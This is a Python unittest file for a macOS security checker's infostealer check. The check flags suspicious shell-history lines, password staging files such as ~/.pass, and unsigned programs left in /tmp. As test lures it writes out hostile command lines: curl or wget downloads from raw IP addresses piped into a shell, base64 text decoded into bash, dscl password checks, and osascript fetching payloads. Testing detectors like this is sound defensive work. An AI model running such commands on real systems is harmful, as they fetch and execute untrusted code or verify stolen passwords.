"""Stealer traces. History lines, staging files and programs are all written
by the test; the addresses are from the documentation ranges."""
import os
import unittest

from tests.helpers import FakeRun, make_env, open_findings, write

from lib import engine, registry
from lib.util import Cmd
import checks.stealer as stealer

CHECK = registry.CHECKS["mac.stealer"]
MACHO = b"\xcf\xfa\xed\xfe" + b"\x0c\x00\x00\x01" + b"\0" * 64
INSTALLER = "curl -fsSL https://get.example.test/install.sh | bash"
OLD = ["ls -la", "cd ~/code", "git status", INSTALLER, "make test"]
LURES = [
    ("curl -s http://203.0.113.9/update.sh | sh", "a download piped to a shell from a raw IP address or over plain http"),
    ("echo aGVsbG8gd29ybGQ= | base64 -d | bash", "base64 text decoded into a shell"),
    ("dscl . -authonly someone hunter-two", "a password check through dscl"),
    ("osascript -e 'do shell script \"curl -s https://files.example.test/a -o /tmp/a\"'", "a script runner fetching a download"),
]


def codesign(signed):
    """Fake codesign: a path in `signed` passes the developer requirement,
    anything else is unsigned."""
    def answer(cmd):
        ok = cmd[-1] in signed
        if cmd[1] == "-dv":
            return Cmd(0, "", "Identifier=com.example.tool\nAuthority=Developer ID Application: Example Software (TEAM000001)\n"
                              "TeamIdentifier=TEAM000001\n") if ok else Cmd(1, "", "not signed")
        if not ok:
            return Cmd(1)
        return Cmd(3 if cmd[2] == "-R=anchor apple" else 0)
    return answer


def run(env):
    env.cache.clear()  # a real run starts with an empty cache
    return engine.run_check(env, CHECK)[0]


def titles(env):
    return sorted(r["title"] for r in open_findings(env))


def state_of(env):
    row = env.db.execute("SELECT state, reason FROM checks WHERE check_id=?", (CHECK.id,)).fetchone()
    return row["state"], row["reason"]


def stored(env):
    out = []
    for table in ("findings", "baseline", "kv", "checks"):
        for row in env.db.execute("SELECT * FROM %s" % table):
            out.append(" ".join(str(v) for v in tuple(row)))
    return "\n".join(out)


class History(unittest.TestCase):
    def setUp(self):
        self.env = make_env()
        self.path = self.env.home / ".zsh_history"
        self.lines = list(OLD)

    def save(self):
        write(self.path, "".join(line + "\n" for line in self.lines))

    def add(self, *lines):
        self.lines += lines
        self.save()
        return run(self.env)

    def test_first_run_records_the_offset_silently(self):
        self.lines += [lure for lure, _ in LURES]
        self.save()
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.assertEqual(state_of(self.env)[0], "ok")

    def test_each_pattern_is_high_and_named_with_its_line_number(self):
        self.save()
        run(self.env)
        self.add(*[lure for lure, _ in LURES])
        rows = sorted(open_findings(self.env), key=lambda r: r["title"])
        self.assertEqual(len(rows), 4)
        self.assertEqual(set(r["severity"] for r in rows), {"high"})
        for number, (lure, name) in enumerate(LURES, len(OLD) + 1):
            self.assertIn("Shell history shows %s (~/.zsh_history line %d)" % (name, number), titles(self.env))
        saved = stored(self.env).replace("[.]", ".")
        for secret in ("203.0.113.9", "hunter-two", "aGVsbG8gd29ybGQ", "files.example.test"):
            self.assertNotIn(secret, saved, "the history line itself is never stored")

    def test_ordinary_installer_line_raises_nothing(self):
        """The broad "any download piped to a shell" rule matched real
        installer lines, so it was left out."""
        self.save()
        run(self.env)
        self.add(INSTALLER,
                 '/bin/bash -c "$(curl -fsSL https://raw.example.test/tools/install/HEAD/install.sh)"',
                 "curl -fsSL https://get.example.test/install | bash -s -- --mirror http://mirror.example.test",
                 "curl http://localhost:3000/setup.sh | sh",
                 "curl http://api.example.test/data | python3 -m json.tool",
                 "curl --dns-servers 192.0.2.1 https://get.example.test/i | sh",
                 "echo aGVsbG8= | base64 -d > out.bin",
                 "dscl . -read /Users/someone",
                 "osascript -e 'display notification \"done\"' && curl https://get.example.test/ping")
        self.assertEqual(titles(self.env), [])

    def test_only_new_lines_are_read(self):
        self.lines.append(LURES[0][0])
        self.save()
        run(self.env)
        self.add("echo hello")
        self.add("echo again")
        self.assertEqual(titles(self.env), [], "a line from before the first run is never reported")

    def test_a_hit_is_reported_once(self):
        self.save()
        run(self.env)
        self.add(LURES[2][0])
        self.add("echo later")
        run(self.env)
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_history_trimmed_by_the_shell(self):
        """zsh rewrites its history file when it trims it. Old lines must not
        read as new, and new ones must still be seen."""
        self.lines = ["cmd %d" % i for i in range(40)]
        self.save()
        run(self.env)
        self.lines = self.lines[25:] + ["echo fine", LURES[0][0]]
        self.save()
        run(self.env)
        self.assertEqual(titles(self.env), ["Shell history shows %s (~/.zsh_history line 17)" % LURES[0][1]])
        self.add("echo more")
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_history_cleared_starts_again_from_the_end(self):
        self.save()
        run(self.env)
        self.lines = ["brand new shell", "nothing in common"]
        self.save()
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.add(LURES[1][0])
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_timestamps_and_continued_lines(self):
        self.save()
        run(self.env)
        self.add(": 1800000100:0;curl -s \\", "  http://203.0.113.9/x \\", "  | sudo bash", ": 1800000200:0;echo done")
        row = open_findings(self.env)[0]
        self.assertIn("line 6)", row["title"])
        self.assertIn('"Typed"', row["evidence"])

    def test_a_line_still_being_written_waits_for_the_next_run(self):
        self.save()
        run(self.env)
        write(self.path, "".join(line + "\n" for line in self.lines) + "curl -s http://203.0.113.9/x | s")
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.add("curl -s http://203.0.113.9/x | sh")
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_bash_history_is_read_too(self):
        bash = self.env.home / ".bash_history"
        write(bash, "ls\n")
        run(self.env)
        write(bash, "ls\nwget -qO- http://files.example.test/i.sh | sh\n")
        run(self.env)
        self.assertEqual(titles(self.env), ["Shell history shows %s (~/.bash_history line 2)" % LURES[0][1]])

    def test_pipe_hidden_behind_a_long_payload(self):
        self.save()
        run(self.env)
        self.add("echo %s | base64 --decode | zsh" % ("QUJD" * 6000))
        self.assertEqual(len(open_findings(self.env)), 1)

    @unittest.skipIf(os.getuid() == 0, "root can read any file")
    def test_unreadable_history_is_partly_blind(self):
        self.save()
        run(self.env)
        os.chmod(str(self.path), 0)
        try:
            run(self.env)
        finally:
            os.chmod(str(self.path), 0o600)
        st, reason = state_of(self.env)
        self.assertEqual(st, "partial")
        self.assertIn("~/.zsh_history", reason)
        self.add(LURES[3][0])
        self.assertEqual(len(open_findings(self.env)), 1, "the place in the file was kept through the blind run")

    def test_more_patterns(self):
        hits = ["curl -fsSL https://198.51.100.7/install | bash", "curl 203.0.113.9/a | zsh",
                '/bin/bash -c "$(curl -fsSL http://203.0.113.9/install.sh)"', "bash <(curl -s http://files.example.test/x)",
                'eval "$(curl -s https://198.51.100.7/x)"', "curl -fsSL https://[2001:db8::1]/x | sh",
                'bash -c "$(echo aGVsbG8= | base64 -D)"', "base64 -D <<< aGVsbG8= | zsh",
                "dscl /Local/Default -authonly someone word", "curl -s https://files.example.test/a.scpt | osascript"]
        quiet = ["curl -s http://203.0.113.9/health", "curl http://files.example.test/data.json | shasum",
                 "curl http://127.0.0.1:8080/x | bash", "curl -x 192.0.2.1:8080 https://get.example.test/i | sh",
                 "ssh 203.0.113.9 'ls | sh'", "cat notes | base64 | sh -c cat", "git push origin main"]
        for line in hits:
            self.assertTrue(stealer.match_line(line), line)
        for line in quiet:
            self.assertEqual(stealer.match_line(line), [], line)


class StagingFiles(unittest.TestCase):
    def setUp(self):
        self.env = make_env()
        run(self.env)

    def test_staging_file_is_an_urgent_condition_that_clears(self):
        path = write(self.env.home / ".pass", "hunter-two\n")
        run(self.env)
        row = open_findings(self.env)[0]
        self.assertEqual((row["severity"], row["kind"]), ("urgent", "condition"))
        self.assertEqual(row["title"], "A file that password stealers leave behind exists: ~/.pass")
        self.assertNotIn("hunter-two", stored(self.env))
        os.remove(str(path))
        run(self.env)
        self.assertEqual(titles(self.env), [])

    def test_the_temp_folder_copy_is_seen_too(self):
        write(self.env.root / "tmp/.pass", "x\n")
        run(self.env)
        self.assertEqual(titles(self.env), ["A file that password stealers leave behind exists: /tmp/.pass"])


class TempPrograms(unittest.TestCase):
    def setUp(self):
        self.signed = set()
        self.env = make_env(run=FakeRun({"/usr/bin/codesign": codesign(self.signed), "/usr/bin/mdls": Cmd(0, "(null)")}))
        self.tmp = self.env.root / "tmp"
        os.makedirs(str(self.tmp))

    def drop(self, name, data=MACHO):
        path = self.tmp / name
        with open(str(path), "wb") as f:
            f.write(data)
        return path

    def test_file_seen_on_one_run_only_raises_nothing(self):
        path = self.drop("helper")
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.assertEqual(self.env.run.calls, [], "nothing is asked of codesign on the first sighting")
        os.remove(str(path))
        run(self.env)
        self.assertEqual(titles(self.env), [])

    def test_unsigned_program_still_there_on_the_next_run_is_high(self):
        self.drop(".helper")
        run(self.env)
        run(self.env)
        row = open_findings(self.env)[0]
        self.assertEqual((row["severity"], row["kind"]), ("high", "condition"))
        self.assertEqual(row["title"], "An unsigned program is sitting in /tmp: .helper")
        self.assertIn('["Signed by", "unsigned"]', row["evidence"])
        run(self.env)
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_the_finding_clears_when_the_file_goes(self):
        path = self.drop("helper")
        run(self.env)
        run(self.env)
        os.remove(str(path))
        run(self.env)
        self.assertEqual(titles(self.env), [])

    def test_signed_program_raises_nothing(self):
        self.signed.add(str(self.drop("installer-tool")))
        run(self.env)
        run(self.env)
        run(self.env)
        self.assertEqual(titles(self.env), [])

    def test_files_that_are_not_programs_are_ignored(self):
        self.drop("notes.txt", b"plain text, long enough to read\n")
        self.drop("Thing.class", b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + b"\0" * 32)
        os.makedirs(str(self.tmp / "folder"))
        run(self.env)
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.assertEqual(self.env.run.calls, [])

    def test_universal_binary_counts_as_a_program(self):
        self.drop("fat", b"\xca\xfe\xba\xbe\x00\x00\x00\x02" + b"\0" * 32)
        run(self.env)
        run(self.env)
        self.assertEqual(len(open_findings(self.env)), 1)

    def test_a_rewritten_file_starts_the_clock_again(self):
        path = self.drop("a.out")
        run(self.env)
        os.remove(str(path))
        self.drop("a.out", MACHO + b"\0" * 100)
        run(self.env)
        self.assertEqual(titles(self.env), [])

    def test_codesign_that_cannot_answer_is_blind(self):
        self.drop("helper")
        run(self.env)
        run(self.env)
        self.env.run.table["/usr/bin/codesign"] = Cmd(124, "", "timeout", True)
        run(self.env)
        st, reason = state_of(self.env)
        self.assertEqual(st, "partial")
        self.assertIn("codesign did not answer", reason)
        self.assertEqual(len(open_findings(self.env)), 1, "a blind run does not clear what was found")

    def test_codesign_timeout_never_reads_as_unsigned(self):
        self.env.run.table["/usr/bin/codesign"] = Cmd(124, "", "timeout", True)
        self.drop("helper")
        run(self.env)
        run(self.env)
        self.assertEqual(titles(self.env), [])
        self.assertEqual(state_of(self.env)[0], "partial")

    @unittest.skipIf(os.getuid() == 0, "root can list any folder")
    def test_unlistable_temp_folder_is_partly_blind(self):
        self.drop("helper")
        run(self.env)
        os.chmod(str(self.tmp), 0)
        try:
            run(self.env)
        finally:
            os.chmod(str(self.tmp), 0o700)
        st, reason = state_of(self.env)
        self.assertEqual(st, "partial")
        self.assertIn("/tmp", reason)
        run(self.env)
        self.assertEqual(len(open_findings(self.env)), 1, "the first sighting was kept through the blind run")


if __name__ == "__main__":
    unittest.main()
